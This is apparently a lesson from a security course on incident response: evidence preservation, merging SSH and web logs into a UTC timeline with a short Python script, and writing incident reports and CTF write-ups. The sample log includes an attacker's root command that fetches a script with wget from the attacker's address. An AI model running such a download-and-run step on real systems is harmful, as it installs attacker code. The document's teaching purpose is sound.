---
id: incident-reports
title: Incident response and reports, from first alert to written timeline
lang: en
minutes: 30
tags: [security, incident-response, reports, ctf]
prereqs: [log-detection-rules]
---

## Learn

An alert is the start of the work, not the end. Someone has to find out what happened, stop it, fix the cause and explain it to people who were not there. This lesson follows one attack from the alert to the written report.

The same writing skills apply to CTF write-ups and bug reports. Employers often read your reports before they meet you, so they are part of your portfolio.

### The four phases

Most teams follow the phases from NIST's incident handling guide. **Preparation** happens before anything goes wrong: logs, contacts, backups and a written plan.

**Detection and analysis** answers what happened and how bad it is. **Containment, eradication and recovery** stops the attacker, removes what they left and brings systems back. **Post-incident activity** is the report and the fixes that stop it happening again.

```mermaid
flowchart LR
  P["prepare"] --> D["detect and analyse"]
  D --> C["contain, remove, recover"]
  C --> L["report and lessons"]
  L --> P
```

<p class="caption">The last phase feeds the first: each incident should leave you better prepared for the next.</p>

### Evidence before cleanup

The first urge is to wipe the server. Don't, yet.

Copy the logs, take a disk snapshot and note what is running first. Once a machine is rebuilt, the questions you did not ask can never be answered.

Contain without destroying evidence. Block the attacker's address, disable the stolen account and cut the server off from the network. Then investigate a copy.

<details><summary>Check yourself: why rotate every password and key on the server, not only the one that was guessed?</summary>

The attacker had root. They could have read any secret on the machine, such as database passwords or API keys, so all of them must be treated as stolen.

</details>

### Worked example: building the timeline

Task: the brute-force rule from the detection lesson fired on web1. Build one timeline from the SSH log and the web access log, then judge the impact.

Step 1, collect the sources. Here auth.log has the logins and sudo use, and the web server's access.log has the requests. In real cases you add firewall logs, cloud audit logs and anything else with a timestamp.

Step 2, put every event on one clock. The access log carries a time zone, +0000. The auth log has none, so check the server's setting before you merge.

Here both are UTC.

Step 3, merge, sort and keep the lines that involve the attacker.

```python
import re
from datetime import datetime

events = []

for line in open("auth.log"):
    stamp = datetime.strptime("2026 " + line[:15], "%Y %b %d %H:%M:%S")
    message = line.split(": ", 1)[1].split(" port ")[0].strip()
    events.append((stamp, "auth", message))

ACCESS = re.compile(r'^(\S+) .*\[([^\]]+)\] "(\S+ \S+)[^"]*" (\d+) (\d+)')
for line in open("access.log"):
    ip, stamp, request, status, size = ACCESS.match(line).groups()
    stamp = datetime.strptime(stamp, "%d/%b/%Y:%H:%M:%S %z").replace(tzinfo=None)
    events.append((stamp, "web ", f"{ip} {request} {status} {size} bytes"))

for stamp, source, text in sorted(events):
    if "203.0.113.45" in text or "COMMAND" in text:
        print(stamp.strftime("%H:%M:%S"), source, text)
```

Output:

```
02:09:58 web  203.0.113.45 GET /wp-login.php 404 162 bytes
02:11:03 auth Failed password for root from 203.0.113.45
02:11:05 auth Failed password for root from 203.0.113.45
02:11:08 auth Failed password for invalid user admin from 203.0.113.45
02:11:10 auth Failed password for invalid user test from 203.0.113.45
02:11:13 auth Failed password for root from 203.0.113.45
02:11:15 auth Failed password for ubuntu from 203.0.113.45
02:11:19 auth Accepted password for ubuntu from 203.0.113.45
02:12:02 auth ubuntu : TTY=pts/0 ; PWD=/home/ubuntu ; USER=root ; COMMAND=/usr/bin/wget http://203.0.113.45/x.sh
02:14:30 web  203.0.113.45 GET /admin/backup.zip 200 5242880 bytes
```

Step 4, read it as a story. The attacker probed the website at 02:09:58, then guessed SSH passwords for a minute. The ubuntu account had a weak password, which worked at 02:11:19.

Forty seconds later they downloaded a script as root.

Step 5, check the result and judge the impact. The last line is the worst: a 5 MB backup was downloaded with status 200, so it left the server. The report must say what was in that backup.

```mermaid
xychart-beta
  title "Attacker events per minute"
  x-axis ["02:09", "02:10", "02:11", "02:12", "02:13", "02:14"]
  y-axis "Events" 0 --> 8
  bar [1, 0, 7, 1, 0, 1]
```

<p class="caption">The burst at 02:11 is the guessing. The single events after it are the real damage.</p>

<details><summary>Check yourself: why was /admin/backup.zip reachable from the internet at all?</summary>

The timeline doesn't say, and that is a finding in itself. It is a second cause, separate from the weak password, and needs its own fix.

</details>

### Writing the incident report

A good report lets a reader who was not there answer three questions: what happened, how bad is it, and what stops it next time. Use this order.

1. Summary: three sentences anyone in the company can read.
2. Impact: which systems, which data, how many users, for how long.
3. Timeline: times in UTC, one line per event, with the source of each.
4. Root causes: usually more than one, like a weak password and a public backup.
5. Actions taken: containment and cleanup, with times.
6. Fixes: each with an owner and a date, like "turn off SSH passwords, use keys only".

Write facts you can show from the evidence. Mark guesses as guesses, such as "we believe x.sh installed a miner, based on the file name; we did not keep a copy". Blame systems and processes, not people.

### CTF write-ups

A **CTF**, short for capture the flag, is a contest where you break deliberately weak programs to find a hidden string, the flag. A write-up explains how you solved a challenge so someone else can learn from it.

A strong write-up gives the challenge name and what you were given. It shows your first ideas, including the wrong ones. Then it shows the step that worked, why, and the commands you ran.

Publish it only after the event ends, as most CTF rules require.

### Explaining it to people who aren't technical

Lead with the impact in their terms, then what you did, then what you need from them. "Someone got into one web server on Monday night and may have copied customer emails from a backup. We have locked them out. We need a decision by Friday on whether to tell customers."

Leave out port numbers and command names. Keep them for the written report.

### Common mistakes

- Wiping the server before copying logs and taking a snapshot.
- Mixing time zones, so events appear in the wrong order.
- Fixing the first cause you find and missing the second one.
- Writing guesses as facts, or blaming the person who chose the weak password.

In one sentence: preserve evidence, build one timeline in one time zone, find every cause, and write a report that a reader who wasn't there can act on.

## Key points

- The phases are prepare, detect and analyse, contain and recover, then report
- Copy logs and snapshot disks before cleaning anything
- One timeline in UTC, built from every source, tells the story
- Most incidents have more than one root cause
- A report gives impact, timeline, causes, actions and owned fixes
- CTF write-ups show your thinking, including the dead ends

## Explain it back

Using the timeline above, explain the incident in three sentences to a manager who isn't technical, then list the two root causes and one fix for each.

## Cards

Q: What are the four phases of incident response?
A: Preparation, detection and analysis, containment eradication and recovery, and post-incident activity.

Q: What should you do before wiping a hacked server?
A: Copy its logs, take a disk snapshot and note what is running.

Q: Why put every timeline event in UTC?
A: Logs from different machines may use different time zones, which puts events in the wrong order.

Q: What are the main parts of an incident report?
A: Summary, impact, timeline, root causes, actions taken and fixes with owners.

Q: What is a CTF write-up?
A: An explanation of how you solved a capture-the-flag challenge, including what failed and the commands that worked.

## Quiz

### An attacker had root on a server. Which secrets must you rotate?
- [ ] Only the password they guessed
- [x] Every password, key and token stored on or used by that server
- [ ] None, if you block their address
> With root they could read anything on the machine.

### Which line belongs in the summary of an incident report?
- [ ] "sshd[2107]: Accepted password for ubuntu"
- [x] "An attacker guessed a weak password and copied a 5 MB backup from one web server"
- [ ] "We ran grep and sort on auth.log"
> The summary states the impact in plain words. Log lines go in the timeline.

### The access log says 02:14 UTC and the auth log says 03:14, with no zone. What do you do?
- [ ] Trust the auth log
- [x] Check the server's time zone setting before merging the two logs
- [ ] Ignore the times and order events by file
> If the server ran on UTC+1, both lines describe the same moment.

## Practice

1. Add a containment section to the timeline: at 02:20 you blocked 203.0.113.45 and at 02:22 you disabled the ubuntu account. Write the two lines as they would appear in the report.
   <details><summary>Solution</summary>"02:20 UTC: blocked 203.0.113.45 at the firewall (action by the on-call engineer)." "02:22 UTC: disabled SSH login for ubuntu and killed its sessions." Each line has a time, an action and who did it.</details>
2. Write the fixes section for this incident, with one fix per root cause.
   <details><summary>Solution</summary>Weak password: turn off SSH password logins and use keys only, owner ops, by next week. Public backup: move backups out of the web root and block /admin from the internet, owner web team, by tomorrow. Missing alert: send the brute-force alert to the on-call phone, owner security, by Friday.</details>
3. Play a beginner CTF such as picoCTF, solve one challenge and publish a write-up with the structure above.
   <details><summary>Solution</summary>Include the challenge name, category and what you were given. Show the first thing you tried, why it failed and the idea that worked, with each command and its output. End with what you learned. Check the event's rules before you publish.</details>
